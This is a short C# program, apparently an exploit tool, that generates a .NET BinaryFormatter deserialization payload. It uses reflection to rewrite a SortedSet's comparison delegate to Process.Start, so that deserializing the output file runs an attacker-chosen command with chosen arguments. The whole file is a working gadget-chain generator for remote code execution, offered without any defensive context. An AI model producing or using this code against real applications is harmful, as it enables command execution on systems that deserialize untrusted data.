using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization.Formatters.Binary;

class GadgetGen6 {
    static void Main(string[] args) {
        string fileName = args[0];    // must ordinal-sort AFTER arguments (fileName = item added 2nd = Compare's x)
        string arguments = args[1];   // must ordinal-sort BEFORE fileName (arguments = root = Compare's y)
        string outFile = args[2];
        if (string.CompareOrdinal(arguments, fileName) >= 0)
            throw new Exception("ORDER: arguments must ordinal-sort BEFORE fileName");
        var d = new Comparison<string>((a, b) => string.CompareOrdinal(a, b));
        var comp = Comparer<string>.Create(d);
        var set = new SortedSet<string>(comp);
        set.Add(arguments);
        set.Add(fileName);
        var fi = typeof(MulticastDelegate).GetField("delegates", BindingFlags.NonPublic | BindingFlags.Instance);
        fi.SetValue(d, new Delegate[] { new Func<string, string, Process>(Process.Start) });
        var bf = new BinaryFormatter();
        using (var ms = new MemoryStream()) { bf.Serialize(ms, set); File.WriteAllBytes(outFile, ms.ToArray()); }
        Console.WriteLine("[+] " + outFile + " (" + new FileInfo(outFile).Length + " bytes)");
    }
}
